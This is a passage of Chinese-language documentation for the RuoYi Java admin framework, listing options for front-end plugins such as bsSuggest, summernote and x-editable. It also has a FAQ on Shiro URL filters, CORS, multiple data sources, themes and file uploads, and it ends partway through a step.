getDataMethod | 'firstByUrl' | 获取数据的方式，url：一直从url请求；data：从 options.data 获取；firstByUrl：第一次从Url获取全部数据，之后从options.data获取
delayUntilKeyup | false | 获取数据的方式 为 firstByUrl 时，是否延迟到有输入时才请求数据
ignorecase | false | 前端搜索匹配时，是否忽略大小写
effectiveFields | [] | 有效显示于列表中的字段，非有效字段都会过滤，默认全部有效
effectiveFieldsAlias | {} | 有效字段的别名对象，用于 header 的显示
searchFields | [] | 有效搜索字段，从前端搜索过滤数据时使用，但不一定显示在列表中。effectiveFields 配置字段也会用于搜索过滤
twoWayMatch | true | 是否双向匹配搜索。为 true 即输入关键字包含或包含于匹配字段均认为匹配成功，为 false 则输入关键字包含于匹配字段认为匹配成功
multiWord | false | 以分隔符号分割的多关键字支持
separator | ',' | 多关键字支持时的分隔符，默认为半角逗号
delay | 300 | 搜索触发的延时时间间隔，单位毫秒
emptyTip | '' | 查询为空时显示的内容，可为 html
searchingTip | '搜索中...' | ajax 搜索时显示的提示内容，当搜索时间较长时给出正在搜索的提示
hideOnSelect | false | 鼠标从列表单击选择了值时，是否隐藏选择列表
autoDropup | false | 选择菜单是否自动判断向上展开。设为 true，则当下拉菜单高度超过窗体，且向上方向不会被窗体覆盖，则选择菜单向上弹出
autoMinWidth | false | 是否自动最小宽度，设为 false 则最小宽度不小于输入框宽度
showHeader | false | 是否显示选择列表的 header。为 true 时，有效字段大于一列则显示表头
showBtn | true | 是否显示下拉按钮
inputBgColor | '' | 输入框背景色，当与容器背景色不同时，可能需要该项的配置
inputWarnColor | 'rgba(255,0,0,.1)' | 输入框内容不是下拉列表选择时的警告色
listStyle | 默认参考描述 | 列表的样式控制 { 'padding-top': 0, 'max-height': '375px', 'max-width': '800px', 'overflow': 'auto', 'width': 'auto', 'transition': '0.3s', '-webkit-transition': '0.3s', '-moz-transition': '0.3s', '-o-transition': '0.3s' }
listAlign | 'left' | 提示列表对齐位置，left/right/auto
listHoverStyle | 'background: #07d; color:#fff' | 提示框列表鼠标悬浮的样式
listHoverCSS | 'jhover' | 提示框列表鼠标悬浮的样式名称
clearable | false | 是否可清除已输入的内容
keyLeft | 37 | 向左方向键，不同的操作系统可能会有差别，则自行定义
keyUp | 38 | 向上方向键
keyRight | 39 | 向右方向键
keyDown | 40 | 向下方向键
keyEnter | 13 | 回车键
fnProcessData | processData | 格式化数据的方法，返回数据格式参考 data 参数
fnGetData | getData | 获取数据的方法，无特殊需求一般不作设置
fnAdjustAjaxParam | null | 调整 ajax 请求参数方法，用于更多的请求配置需求。如对请求关键字作进一步处理、修改超时时间等
fnPreprocessKeyword | null | 搜索过滤数据前，对输入关键字作进一步处理方法。注意，应返回字符串

 // suggest 常用方法
 $("input#test").bsSuggest("disable"); // 禁用提示
 $("input#test").bsSuggest("enable"); // 启用提示
 $("input#test").bsSuggest("destroy"); // 销毁插件
 $("input#test").bsSuggest("version"); // 查看版本

 $("#test").bsSuggest('init', {
 url: "/rest/sys/getuserlist?keyword=",
 effectiveFields: ["userName", "email"],
 searchFields: [ "shortAccount"],
 effectiveFieldsAlias:{userName: "姓名"},
 clearable: true,
 idField: "userId",
 keyField: "userName"
 }).on('onDataRequestSuccess', function (e, result) {
 console.log('onDataRequestSuccess: ', result);
 }).on('onSetSelectValue', function (e, selectedData, selectedRawData) {
 console.log('onSetSelectValue: ', e.target.value, selectedData, selectedRawData);
 }).on('onUnsetSelectValue', function () {
 console.log('onUnsetSelectValue');
 }).on('onShowDropdown', function (e, data) {
 console.log('onShowDropdown', e.target.value, data);
 }).on('onHideDropdown', function (e, data) {
 console.log('onHideDropdown', e.target.value, data);
 });

## bootstrap-typeahead

 * 基于`bootstrap`的一款搜索自动补全插件[bootstrap-typeahead](https://github.com/bassjobsen/Bootstrap-3-Typeahead)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 搜索自动补全 `form/autocomplete.html`（项目使用需要引入js）

<th:block th:include="include :: bootstrap-typeahead-js" />

属性 | 类型 | 默认值 | 描述
---|---|---|---
source | array, function | [ ] | 要查询的数据源。可能是一个字符串数组，一个具有name属性或函数的JSON对象数组。该函数接受两个参数， query 即输入字段中的值和 process 回调。该函数可以通过 process 回调的单个参数直接或异步返回数据源来同步使用。
items | number | 8 | 在下拉列表中显示的最大项目数。也可以设置为“全部”
minLength | number | 1 | 触发自动填充建议之前所需的最小字符长度。您可以将其设置为0，因此即使在调用查找功能时没有文本时也会显示建议。
showHintOnFocus | boolean | false | 一旦输入得到焦点，就可以在适用时显示提示。
scrollHeight | number, function | 0 | 可滚动父容器向下滚动的像素数（滚出视口）。
matcher | function | case insensitive | 用于确定查询是否匹配项的方法。接受单个参数， item 用于测试查询。访问当前查询 this.query。true如果查询是匹配，则返回一个布尔值。
sorter | function | exact match,case sensitive,case insensitive | 用于对自动完成结果进行排序的方法。接受单个参数， items 并具有类型头实例的范围。引用当前查询 this.query.
updater | function | returns selected item | 用于返回所选项目的方法。接受单个参数， item 并具有类型头实例的范围。
highlighter | function | highlights all default matches | 用于突出显示自动完成结果的方法。接受单个参数， item 并具有类型头实例的范围。应该返回html
displayText | function | item.name item | 用于获取源的项目的文本表示的方法。接受单个参数， item 并具有类型头实例的范围。应该返回一个String。
autoSelect | boolean | true | 允许您指定是否自动选择第一个建议。关闭自动选择也意味着如果没有选择 enter 或被 tab 击中，输入将不会被清除。
afterSelect | function | $.noop() | 调用功能在选择一个项目后执行。它将当前活动项目置于参数中（如果有）。
delay | integer | 0 | 在查找之间增加延迟。
addItem | JSONobject | false | 将项目添加到列表的末尾，例如“新建条目”。例如，当在数据列表中找不到某个项目时，可以使用该对话框。

## jquery-cxselect

 * 基于`jquery`的一款联动下拉菜单插件[jquery-cxselect](https://github.com/ciaoca/cxSelect)

代码演示参考 若依系统 → 实例演示 → 表单元素 → 多级联动下拉 `form/cxselect.html`（项目使用需要引入js）

<th:block th:include="include :: jquery-cxselect-js" />

属性 | 默认值 | 描述
---|---|---
selects | [ ] | 下拉选框组。输入 select 的 className
url | null | 整合列表数据接口地址（URL）每个选框的内容使用各自的接口地址，
data | null | 自定义数据，类型为数组，数据使用 JSON 格式。
emptyStyle | null | 子集无数据时 select 的状态。可设置为："none"(display:none), "hidden"(visibility:hidden)
required | false | 是否为必选。设为 false 时，会在列表头部添加 firstTitle 选项。
firstTitle | '请选择' | 选框第一个项目的标题（仅在 required 为 false 时有效）
firstValue | '' | 选框第一个项目的值（仅在 required 为 false 时有效）
jsonSpace | '' | 数据命名空间
jsonName | 'n' | 数据标题字段名称（用于 option 的标题）
jsonValue | '' | 数据值字段名称（用于 option 的 value，没有值字段时使用标题作为 value）
jsonSub | 's' | 子集数据字段名称

在父元素上的 `data-` 属性。

 <div id="element_id" data-url="cityData.min.json" data-selects="province,city,area" data-required="true"></div>

名称 | 说明
---|---
data-selects | 下拉选框组。输入 select 的 className，使用英文逗号分隔的字符串
data-url | 列表数据接口地址（此处只能设置 URL，自定义需要在参数中设置）
data-empty-style | 子集无数据时 select 的状态
data-required | 是否为必选
data-first-title | 选框第一个项目的标题
data-first-value | 选框第一个项目的值
data-json-space | 数据命名空间
data-json-name | 数据标题字段名称
data-json-value | 数据值字段名称
data-json-sub | 子集数据字段名称

在 `<select>` 元素上的 `data-` 属性

 <select class="province" data-value="浙江省" data-required="false" data-first-title="选择省"></select>

名称 | 说明
---|---
data-value | 默认选中值
data-url | 列表数据接口地址
data-required | 是否为必选
data-query-name | 传递上一个选框值的参数名称（默认使用上一个选框的 name 属性值）
data-first-title | 选框第一个项目的标题
data-first-value | 选框第一个项目的值
data-json-space | 数据命名空间
data-json-name | 数据标题字段名称
data-json-value | 数据值字段名称

`API` 接口

 var cxSelectApi;
 // 方法一：
 cxSelectApi = $.cxSelect($('#element_id'), {
 selects: ['province', 'city', 'area']
 });

 // 方法二：
 $('#element_id').cxSelect({
 selects: ['province', 'city', 'area']
 }, function(api) {
 cxSelectApi = api;
 });

名称 | 说明
---|---
attach() | 绑定，调用时会自动进行绑定，用于使用detach解除绑定后，进行重新绑定。
detach() | 解除绑定，解除绑定后，不再具有联动效果。
clear(index) | 清空选项，清空第 index 个 select 自身及之后的 select 的选项。index: select 的序号，从 0 开始。
setOptions(settings) | 重新设置参数，settings: 与调用时参数一致。

## summernote

 * [summernote](https://github.com/summernote/summernote)是一款富文本编辑器

1、<th:block th:include="include :: summernote-css" /> 2、<th:block th:include="include :: summernote-js" />

 * 自定义样式，您可以使用`styleTags`选项设置自己的样式选择。

 $('#summernote').summernote({
 styleTags: ['p', {
 title: 'Blockquote',
 tag: 'blockquote',
 className: 'blockquote',
 value: 'blockquote'
 },
 'pre', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6'],
 });

 * 自定义`fontNames`，您可以使用`fontNames`选项定义字体。

 $('#summernote').summernote({
 fontNames: ['Arial', 'Arial Black', 'Comic Sans MS', 'Courier New']
 });

 * 自定义字体大小单位，您可以使用`fontSizeUnits`选项设置可用的字体大小单位。

 $('#summernote').summernote({
 fontSizeUnits: ['px', 'pt']
 });

 * 自定义自定义行高，您可以覆盖默认列表并指定一个自定义列表。

 $('#summernote').summernote({
 lineHeights: ['0.2', '0.3', '0.4', '0.5', '0.6', '0.8', '1.0', '1.2', '1.4', '1.5', '2.0', '3.0']
 });

 * 自定义占位符，您可以定义占位符`placeholder`选择。

 $('#summernote').summernote({
 placeholder: 'write here...'
 });

 * 禁用拖拽，你可以禁用拖拽`disableDragAndDrop`选择。

 $('#summernote').summernote({
 disableDragAndDrop: true
 });

 * 禁用快捷键，你可以禁用自定义快捷键`shortcuts`选择

 $('#summernote').summernote({
 shortcuts: false
 });

 * 禁用TAB，您可以使用`tabDisable`选项禁用

 $('#summernote').summernote({
 tabDisable: false
 });

 * 对`CodeView`的`XSS`保护 `Summernote`为`CodeView`提供了`XSS`保护。它由`iframe`的过滤标签和白名单组成。
白名单过滤器默认情况下处于启用状态，但过滤标签未启用。 您可以通过以下选项打开和关闭它们。

 $('#summernote').summernote({
 codeviewFilter: false,
 codeviewIframeFilter: true
 });

`API` 接口

 // 示例代码插入文本“hello world”
 $('#summernote').summernote('editor.insertText', 'hello world'));

 // 您可以通过API切换editable/codable视图。
 $('#summernote').summernote('codeview.toggle');

 // 为当前用户创建一个范围对象的选择。
 var range = $('#summernote').summernote('createRange');

 // 您可以通过API禁用/恢复编辑器。
 $('#summernote').summernote('disable');
 $('#summernote').summernote('enable');

 // 禁用拼写检查
 $('#summernote').summernote({ spellCheck: true });

 // 禁用语法浏览器插件
 $('#summernote').summernote({ disableGrammar: false });

 // 在当前summernote设定一个焦点
 $('#summernote').summernote('focus');

 // 您可以通过API切换全屏视图。
 $('#summernote').summernote('fullscreen.toggle');

 // 您可以使用isFullscreen来以编程方式确定Summernote是否处于全屏模式，这将返回true或false。
 $('#summernote').summernote('fullscreen.isFullscreen');

 // 编辑区域的需求 <p><br></p>焦点,即使内容是空的。所以summernote支持这个方法帮助检查内容是空的。
 if ($('#summernote').summernote('isEmpty')) {
 alert('editor content is empty');
 }

 // 清除编辑器内容并删除所有存储的历史记录。
 $('#summernote').summernote('reset');

 // saveRange在内部保存当前用户选择。
 $('#summernote').summernote('saveRange');

 // restoreRange恢复当前保存的范围
 $('#summernote').summernote('restoreRange');

 // 撤销和重做最后一个命令
 $('#summernote').summernote('undo');
 $('#summernote').summernote('redo');

 // 字体风格的API backColor, foreColor
 $('#summernote').summernote('backColor', 'red');
 $('#summernote').summernote('foreColor', 'blue');

 // bold, italic, underline, strikethrough 粗体、斜体、下划线、删除线设置字体样式。
 $('#summernote').summernote('bold');
 $('#summernote').summernote('italic');
 $('#summernote').summernote('underline');
 $('#summernote').summernote('strikethrough');

 // 设置字体大小
 $('#summernote').summernote('fontSize', 20);

 // 设置字体大小单位。
 $('#summernote').summernote('fontSizeUnit', 'pt');

 // 清除一个样式
 $('#summernote').summernote('removeFormat');

 // 设置上标或下标
 $('#summernote').summernote('superscript');
 $('#summernote').summernote('subscript');

 // 将当前段落更改为<h1>〜<h6>。
 $('#summernote').summernote('formatH2');
 $('#summernote').summernote('formatH6');

 // 在当前段落上缩进或减少缩进。
 $('#summernote').summernote('indent');
 $('#summernote').summernote('outdent');

 // 切换有序列表和无序列表
 $('#summernote').summernote('insertOrderedList');
 $('#summernote').summernote('insertUnorderedList');

 // 插入一段
 $('#summernote').summernote('insertParagraph');

 // 设置段落的对齐方式。
 $('#summernote').summernote('justifyLeft');
 $('#summernote').summernote('justifyRight');
 $('#summernote').summernote('justifyCenter');
 $('#summernote').summernote('justifyFull');

 // 设置行高。
 $('#summernote').summernote('lineHeight', 20);

 // 创建链接并取消链接
 $('#summernote').summernote('createLink', {
 text: "This is the Summernote's Official Site",
 url: 'http://summernote.org',
 isNewWindow: true
 });

 $('#summernote').summernote('unlink');

 // 插入图像。
 $('#summernote').summernote('insertImage', url, filename);

 // 插入一个元素或textnode。
 var node = document.createElement('div');
 $('#summernote').summernote('insertNode', node);

 // 插入文字。
 $('#summernote').summernote('insertText', 'Hello, world');

 // 粘贴HTML字符串。
 $('#summernote').summernote('pasteHTML', HTMLstring);

## x-editable

 * 组件`bootstrap-table`的行内编辑解决方案[x-editable](https://github.com/vitalets/x-editable)。

代码演示参考 若依系统 → 实例演示 → 表格 → 表格行内编辑 `table/editable.html`（项目使用需要引入css和js）

1、<th:block th:include="include :: bootstrap-editable-css" />
2、<th:block th:include="include :: bootstrap-table-editable-js" />

属性 | 类型 | 预设值 | 说明
---|---|---|---
ajaxOptions | null | null | 提交ajax请求的其他选项 `ajaxOptions: { type: 'put', dataType: 'json'}`
anim | string | false | 动画速度（仅限行内模式）
autotext | string | `auto` | 允许根据元素的值自动设置元素的文本。 可以是`auto \| always \| never。`适用于选择和日期。 例如，如果下拉列表为`{1：'a'，2：'b'}`且元素值设置为`1`，则其`html`将自动设置为`a`。`auto -`仅当元素为空时，才会自动设置自动文本。`always\|never -`尝试`|`绝不设置元素的文本。
defaultValue | string/object | null | 若原始字段值为空`（null \| undefined \|''）`，将在输入中显示的值。
disabled | boolean | false | 设置可编辑的禁用状态
display | function/boolean | null | 在元素的text中进行value的自定义显示。如果为null，则使用默认输入的显示。如果为false，则不会调用显示方法，元素的文本将不会更改。
emptyclass | string | editable-empty | 当可编辑文本为空时应用的CSS类。
emptytext | string | `Empty` | 元素为空时显示的文本。
errorsince | function | null | 错误回调。 请求失败时调用（ response status！= 200）。当您想要解析错误响应并显示自定义消息时有用。 返回类型必须为string (要在错误块中显示的消息)。
highlight | string/boolean | #FFFF80 | 用于在更新后显示高亮元素的颜色。 通过CSS3过渡实现，适用于现代浏览器。
mode | string | `popup` | 编辑模式，可以是`popup`弹出式或`inline`行内式
name | string | null | 字段名称。 将在服务器上提交。 可以从id属性中获取
onblur | string | `cancel` | 用户在容器外部单击时的操作。 可以`cancel\|submit\|ignore`(`取消|提交|忽略`)。设置忽略允许同时打开几个容器。
params | object/function | null | 提交的其他参数。 如果定义为object- 它将附加到原始ajax数据（pk，name和value）。如果定义为 function - 返回的对象将覆盖原始的ajax数据。
pk | string/object/function | null | 可编辑对象的主键（例如，数据库中的记录ID）。 对于复合键，使用对象，例如`{id：1，lang：'en'}`。可以通过函数动态计算。
placement | string | `top` | 容器相对于元素的放置。可以是`top\|right\|bottom\|left`（`顶部|右侧|底部|左侧`）。无法应用在行内式编辑模式。
savenochange | boolean | false | 是否在未提交但保存表单时保存或取消。
selector | string | null | 如果提供了选择器，则可编辑将委派给指定的目标。对动态生成的DOM元素有效。
send | string | `auto` | 在服务器上发送数据的策略。可以是`auto \| always \| never`（`自动|一直|永不`）。 仅当定义了pk和url时，才会在服务器上发送'auto'数据，否则新值将存储在本地。
showbuttons | boolean/string | true | 显示按钮的位置：`left（true）\| bottom \| false`（`左侧|底部|隐藏`）。没有按钮将自动提交。
success | function | null | 成功回调。 在服务器上成功发送值并且响应状态= 200时调用。用于处理json响应。 例如，如果您的后端响应可以是`{success：true}`或`{success：false，msg：'server error'}`，则可以在此回调中检查它。
toggle | string | `click` | 如何切换至编辑模式。`click\| dblclick \| mouseenter \| manual`(`点击|双击|指针穿过|手动`)。设置为手动时，您应手动调用可编辑的显示/隐藏方法。
type | string | `text` | 输入类型。可以是`text\|textarea\|select\|date\|checklist`等
unsavedclass | string | `editable-unsaved` | 存储值但未发送到服务器时应用的CSS（pk为空或send='never'）。如果您在本地使用可编辑项并将它们一起提交，则可以将其设置为null。
url | string/function | null | 要提交的网址，例如'/post'。如果是函数 - 它将被调用，而不使用`ajax`。 函数应返回对象以运行失败/完成回调。
validate | function | null | 客户端验证的功能。 如果返回字符串 - 表示验证未通过，且会将返回值显示。 从1.5.1开始，您可以通过从validate返回对象来修改提交的值：
value | mixed | element’s text | 输入的初始值。 如果未设置，则取自元素的文本。请注意，如果元素的文本为空 - 文本将从值自动生成，可以自定义（请参阅autotext选项）。

---

## 如何不登录直接访问

在`ShiroConfig`中设置`filterChainDefinitionMap`配置`url=anon`

 	/admins/**=anon

# 表示该 uri 可以匿名访问

 	/admins/**=auth

# 表示该 uri 需要认证才能访问

 	/admins/**=authcBasic

# 表示该 uri 需要 httpBasic 认证

 	/admins/**=perms[user:add:*]

# 表示该 uri 需要认证用户拥有 user:add:* 权限才能访问

 	/admins/**=port[8080]

# 表示该 uri 需要使用 8080 端口

 	/admins/**=roles[admin]

# 表示该 uri 需要认证用户拥有 admin 角色才能访问

 	/admins/**=ssl

# 表示该 uri 需要使用 https 协议

 	/admins/**=user

# 表示该 uri 需要认证或通过记住我认证才能访问

 	/logout=logout

# 表示注销,可以当作固定配置

 	注意：
 	anon，authcBasic，authc，user 是认证过滤器。
 	perms，roles，ssl，rest，port 是授权过滤器。

## 如何更换项目包路径

> 懒人可以使用[若依框架包名修改器](https://gitee.com/lpf_project/common-tools)一键替换。

1、更换目录名称

 ├── xxxxx
 │ └── xxxxx-admin
 │ └── xxxxx-common
 │ └── xxxxx-framework
 │ └── xxxxx-generator
 │ └── xxxxx-quartz
 │ └── xxxxx-system
 │ └── pom.xml

2、更换顶级目录中的`pom.xml`

 <modules>
 	<module>xxxxx-admin</module>
 	<module>xxxxx-framework</module>
 	<module>xxxxx-system</module>
 	<module>xxxxx-quartz</module>
 	<module>xxxxx-generator</module>
 	<module>xxxxx-common</module>
 </modules>

3、更换项目所有包名称`com.ruoyi.xxx`换成`com.xxxxx.xxx`

提示

DataScopeAspect，DataSourceAspect，LogAspect 这三个类@Pointcut注解上面的包路径也需要替换com.xxxxx

CaptchaConfig 这个类验证码文本生成器参数KAPTCHA_TEXTPRODUCER_IMPL的包路径也需要替换com.xxxxx

ApplicationConfig 这个类@MapperScan注解上面的包路径也需要替换com.xxxxx

4、更换`application.yml`指定要扫描的`Mapper`类的包的路径`typeAliasesPackage`包路径名称替换`com.xxxxx`

## 业务模块访问出现404

1、单应用检查

 * 确认此用户是否已经配置菜单
 * 确认此角色是否已经配置菜单权限
 * 确认此菜单`url`是否和`后台地址`一致

如参数管理，后台地址配置`@RequestMapping("/system/config")`对应参数管理`url`为`/system/config`

2、多模块检查（多了几个步骤）

 * `pom.xml` 引入了业务子系统
 * `ruoyi-admin` 添加业务子模块的依赖
 * `ruoyi-xxxxx` 新增业务模块pom检查配置是否正确

PS：IDEA可能存在缓存，需要清理下缓存在编译。

提示

如果业务模块和项目的包名不一致，需要在启动类上指定扫描包路径，如 `@SpringBootApplication(exclude = { DataSourceAutoConfiguration.class }, scanBasePackages = { "com.ruoyi.*", "com.test.*" })` 或者加上`@ComponentScan({ "com.ruoyi.*", "com.test.*" })`

## IDEA更改页面不重启

经常有小伙伴问到这个问题，为什么我的用IDEA修改html页面之后不实时生效呢？

1、修改IDEA设置 `File` -> `Settings` -> `Build Execution Deployment` -> `Build Project automatically` 勾选

2、勾选Running `Ctrl` \+ `Shift` \+ `Alt` \+ `/` 然后选择 `Registry`，勾上 `Compiler.autoMake.allow.when.app.running`

PS：Eclipse开发工具无需任何配置。

## 如何使用多数据源

对于只有两个数据源直接配置`slave`加入注解即可。

 1. 在 `resources` 目录下修改`application-druid.yml`

# 开启从库

 enabled: true
 url: 数据源
 username: 用户名
 password: 密码

 2. 在`Service`实现中添加`DataSource`注解

 @DataSource(value = DataSourceType.SLAVE)
 public List<User> selectUserList()
 {
 return mapper.selectUserList();
 }

如果涉及到两个以上数据源，参考配置 [多数据源](../document/htsc.html#多数据源)

## 如何更换主题皮肤

1、项目主页-个人信息中选择切换主题

2、修改主框架页-默认皮肤，在菜单`参数设置`修改参数键名`sys.index.skinName`支持如下几种皮肤

 * 蓝色 skin-blue
 * 绿色 skin-green
 * 紫色 skin-purple
 * 红色 skin-red
 * 黄色 skin-yellow

3、修改主框架页-侧边栏主题，在菜单`参数设置`修改参数键名`sys.index.sideTheme`支持如下几种主题

 * 深色主题theme-dark
 * 浅色主题theme-light

注：如需新增修改皮肤主题可以在`skins.css`中调整

提示

顶部默认主题颜色在`skins.css`

 /** 蓝色主题 skin-blue **/
 .navbar, .skin-blue .navbar {
 	background-color: #3c8dbc
 }

左侧默认主题颜色在`static\css\style.css`

 .navbar-static-side {
 background: #2f4050;
 }

 nav .logo {
 background-color: #367fa9;
 }

## 如何使用横向菜单

默认的导航菜单都是在左侧，如果需要横向导航菜单可以做如下配置。

1、点击顶部最右侧个人中心头像，切换为横向菜单。（局部设置）

2、在参数管理设置`主框架页-菜单导航显示风格`，键值为`topnav`为顶部导航菜单。（全局设置）

## 如何获取用户登录信息

 1. 第一种方法

 // 获取当前的用户信息
 User currentUser = ShiroUtils.getSysUser();
 // 获取当前的用户名称
 String userName = currentUser.getUserName();

 2. 第二种方法（子模块可使用）

 // 获取当前的用户名称
 String userName = (String) PermissionUtils.getPrincipalProperty("userName");

3、界面获取当前用户信息（支持任意th标签）

 <input th:value="${@permission.getPrincipalProperty('userName')}">

4、js中获取当前用户信息

 var userName = [[${@permission.getPrincipalProperty('userName')}]];

## 如何防止请求重复提交

 1. 前端通过`js`控制

 // 禁用按钮
 $.modal.disable();
 // 启用按钮
 $.modal.enable();

 2. 后端通过`@RepeatSubmit`注解控制

 /**
 * 在对应方法添加注解 @RepeatSubmit
 */
 @RepeatSubmit
 public AjaxResult editSave()

## 如何配置允许跨域访问

现在开发的项目一般都是前后端分离的项目，所以跨域访问会经常使用。

1、单个控制器方法`CORS`注解

 @RestController
 @RequestMapping("/system/test")
 public class TestController {

 @CrossOrigin
 @GetMapping("/{id}")
 public AjaxResult getUser(@PathVariable Integer userId) {
 // ...
 }

 	@DeleteMapping("/{userId}")
 public AjaxResult delete(@PathVariable Integer userId) {
 // ...
 }
 }

2、整个控制器启用`CORS`注解

 @CrossOrigin(origins = "http://ruoyi.vip", maxAge = 3600)
 @RestController
 @RequestMapping("/system/test")
 public class TestController {

 @GetMapping("/{id}")
 public AjaxResult getUser(@PathVariable Integer userId) {
 // ...
 }

 	@DeleteMapping("/{userId}")
 public AjaxResult delete(@PathVariable Integer userId) {
 // ...
 }
 }

3、全局`CORS`配置（在`ResourcesConfig`重写`addCorsMappings`方法）

 /**
 * web跨域访问配置
 */
 @Override
 public void addCorsMappings(CorsRegistry registry)
 {
 	// 设置允许跨域的路径
 	registry.addMapping("/**")
 			// 设置允许跨域请求的域名
 			.allowedOrigins("*")
 			// 是否允许证书
 			.allowCredentials(true)
 			// 设置允许的方法
 			.allowedMethods("GET", "POST", "DELETE", "PUT")
 			// 设置允许的header属性
 			.allowedHeaders("*")
 			// 跨域允许时间
 			.maxAge(3600);
 }

## 如何实现滑块验证码

[参考集成aj-captcha实现滑块验证码](../document/cjjc.html#集成aj-captcha实现滑块验证码)

## 日期插件精确到时分秒

1、界面设置时间格式`data-format`，选择类型`data-type`属性。

 <li class="select-time">
 <label>创建时间： </label>
 <input type="text" class="time-input" placeholder="开始时间" name="params[beginTime]" data-type="datetime" data-format="yyyy-MM-dd HH:mm:ss"/>
 <span>-</span>
 <input type="text" class="time-input" placeholder="结束时间" name="params[endTime]" data-type="month" data-format="yyyy-MM"/>
 </li>

2、通过js函数设置 `datetimepicker`日期控件可以设置`format`

 $('.input-group.date').datetimepicker({
 format: 'yyyy-mm-dd hh:ii:ss',
 autoclose: true,
 minView: 0,
 minuteStep:1
 });

`laydate`日期控件可以设置`common.js` 配置`type=datetime`

 layui.use('laydate', function() {
 	var laydate = layui.laydate;
 	var startDate = laydate.render({
 		elem: '#startTime',
 		max: $('#endTime').val(),
 		theme: 'molv',
 		trigger: 'click',
 		type : 'datetime',
 		done: function(value, date) {
 			// 结束时间大于开始时间
 			if (value !== '') {
 				endDate.config.min.year = date.year;
 				endDate.config.min.month = date.month - 1;
 				endDate.config.min.date = date.date;
 			} else {
 				endDate.config.min.year = '';
 				endDate.config.min.month = '';
 				endDate.config.min.date = '';
 			}
 		}
 	});
 	var endDate = laydate.render({
 		elem: '#endTime',
 		min: $('#startTime').val(),
 		theme: 'molv',
 		trigger: 'click',
 		type : 'datetime',
 		done: function(value, date) {
 			// 开始时间小于结束时间
 			if (value !== '') {
 				startDate.config.max.year = date.year;
 				startDate.config.max.month = date.month - 1;
 				startDate.config.max.date = date.date;
 			} else {
 				startDate.config.max.year = '';
 				startDate.config.max.month = '';
 				startDate.config.max.date = '';
 			}
 		}
 	});
 });

## 代码生成不显示新建表

默认条件需要表注释，特殊情况可在`GenMapper.xml`去除`table_comment`条件

 <select id="selectTableByName" parameterType="String" resultMap="TableInfoResult">
 	<include refid="selectGenVo"/>
 	where table_comment <> '' and table_schema = (select database())
 </select>

提示

如果版本>=4.0不需要表注解，在代码生成页面导入即可。

## 提示您没有数据的权限

这种情况都属于权限标识配置不对在`菜单管理`配置好权限标识（菜单&按钮）

 1. 确认此用户是否已经配置角色
 2. 确认此角色是否已经配置菜单权限
 3. 确认此菜单权限标识是否和后台代码一致

如参数管理
后台配置`@RequiresPermissions("system:config:view")`对应参数管理权限标识为`system:config:view`

注：如需要角色权限，配置角色权限字符 使用`@RequiresRoles("admin")`

## 富文本编辑器文件上传

富文本控件采用的`summernote`，图片上传处理需要设置`callbacks`函数

 $('.summernote').summernote({
 	height : '220px',
 	lang : 'zh-CN',
 	callbacks: {
 		onImageUpload: function(files, editor, $editable) {
 			var formData = new FormData();
 			formData.append("file", files[0]);
 			$.ajax({
 	 type: "POST",
 	 url: ctx + "common/upload",
 	 data: data,
 	 cache: false,
 	 contentType: false,
 	 processData: false,
 	 dataType: 'json',
 	 success: function(result) {
 	 if (result.code == web_status.SUCCESS) {
 	 	$(obj).summernote('editor.insertImage', result.url, result.fileName);
 					} else {
 						$.modal.alertError(result.msg);
 					}
 	 },
 	 error: function(error) {
 	 $.modal.alertWarning("图片上传失败。");
 	 }
 	 });
 		}
 	}
 });

## 富文本编辑器底部回弹

富文本控件采用的`summernote`，如果不需要底部回弹设置`followingToolbar: false`

 $('.summernote').summernote({
 	placeholder: '请输入公告内容',
 	height : 192,
 	lang : 'zh-CN',
 	followingToolbar: false,
 	callbacks: {
 		onImageUpload: function (files) {
 			sendFile(files[0], this);
 		}
 	}
 });

## 富文本对话框回弹顶部

富文本控件采用的`summernote`，点击下方的各种按钮的弹框时，页面会回到顶部，滚到顶部会使用户体验很不好，如需要置于弹框的`body`中，可以设置`dialogsInBody: true`

 $('.summernote').summernote({
 	placeholder: '请输入公告内容',
 	height : 192,
 	lang : 'zh-CN',
 	dialogsInBody: true,
 	callbacks: {
 		onImageUpload: function (files) {
 			sendFile(files[0], this);
 		}
 	}
 });

## 如何创建新的菜单页签

创建新的页签有以下两种方式（js&html）

 // 方式1 打开新的选项卡
 function dept() {
 	var url = ctx + "system/dept";
 	$.modal.openTab("部门管理", url);
 	// 如果需要打开并刷新 $.modal.openTab("部门管理", url, true);
 }

 // 方式2 选卡页同一页签打开
 function dept() {
 	var url = ctx + "system/dept";
 	$.modal.parentTab("部门管理", url);
 }

 // 方式3 html创建
 <a class="menuItem" href="/system/dept">部门管理</a>
 // 如果需要打开并刷新
 <a class="menuItem" data-refresh="true" href="/system/dept">部门管理</a>

## 表格数据进行汇总统计

对于某些数据需要对金额，数量等进行汇总，可以配置`showFooter: true`表示尾部统计

 // options 选项中添加尾部统计
 showFooter: true,
 // columns 中添加
 {
 	field : 'balance',
 	title : '余额',
 	sortable: true,
 	footerFormatter:function (value) {
 		var sumBalance = 0;
 		for (var i in value) {
 			sumBalance += parseFloat(value[i].balance);
 		}
 		return "总金额：" + sumBalance;
 	}
 },

## 表格设置行列单元格样式

1、`options`参数中配置属性

 rowStyle: rowStyle,

2、对应js添加响应方法（根据`row`或`index`定义规则）即可

 function rowStyle(row, index) {
 	var style = { css: { 'color': '#ed5565' } };
 	return style;
 }

## 文件上传大小限制配置

`Spring Boot`默认最大`request size`为`10MB(1048576 bytes)`。

如果超出默认大小会提示异常信息。

 Maximum upload size exceeded; nested exception is java.lang.IllegalStateException: org.apache.tomcat.util.http.fileupload.FileUploadBase$FileSizeLimitExceededException: The field avatarfile exceeds its maximum permitted size of 10485760 bytes.

可以通过配置文件增加以下内容解决:

 spring:
 servlet:
 multipart:

# 文件最大

 max-file-size: 20MB

# 设置总上传数据总大小

 max-request-size: 20MB

## 如何去除文件上传按钮

在一些特定情况不需要文件上传的小图标操作，可以把他们去掉。

这里`layoutTemplates`为上传控件模板，可以在这里重写上传控件中的元素样式

 $("#xxxx").fileinput({
 ....
 	layoutTemplates: {
 		actionDelete: '',
 		actionUpload: '',
 		actionZoom: '',
 		indicator: ''
 		.....
 	},
 	....

## 如何去除数据监控广告

服务监控中使用的`Driud`，默认底部有阿里的广告。如果是一个商业项目这个是很不雅也是不允许的

 1. 找到本地maven库中的对应的druid-1.1.xx.jar文件，用压缩包软件打开
 2. 找到support/http/resource/js/common.js, 打开找到 buildFooter 方法

